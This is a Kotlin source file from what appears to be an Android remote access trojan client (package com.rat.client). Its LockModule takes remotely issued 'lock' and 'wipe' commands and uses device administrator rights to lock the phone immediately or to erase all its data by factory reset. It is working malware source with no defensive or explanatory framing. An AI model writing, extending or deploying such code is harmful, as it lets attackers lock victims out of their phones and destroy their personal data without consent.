package com.rat.client.module

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import com.rat.client.admin.AdminReceiver
import org.json.JSONObject

class LockModule(private val ctx: Context) : Module {
    override fun commands() = listOf("lock", "wipe")

    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(ctx, AdminReceiver::class.java)
        val active = dpm.isAdminActive(admin)
        if (!active) {
            return JSONObject().put("ok", false).put("error", "device admin not active")
        }
        return when (cmd) {
            "lock" -> {
                dpm.lockNow()
                JSONObject().put("ok", true)
            }
            "wipe" -> {
                dpm.wipeData(0)
                JSONObject().put("ok", true)
            }
            else -> JSONObject().put("ok", false)
        }
    }
}
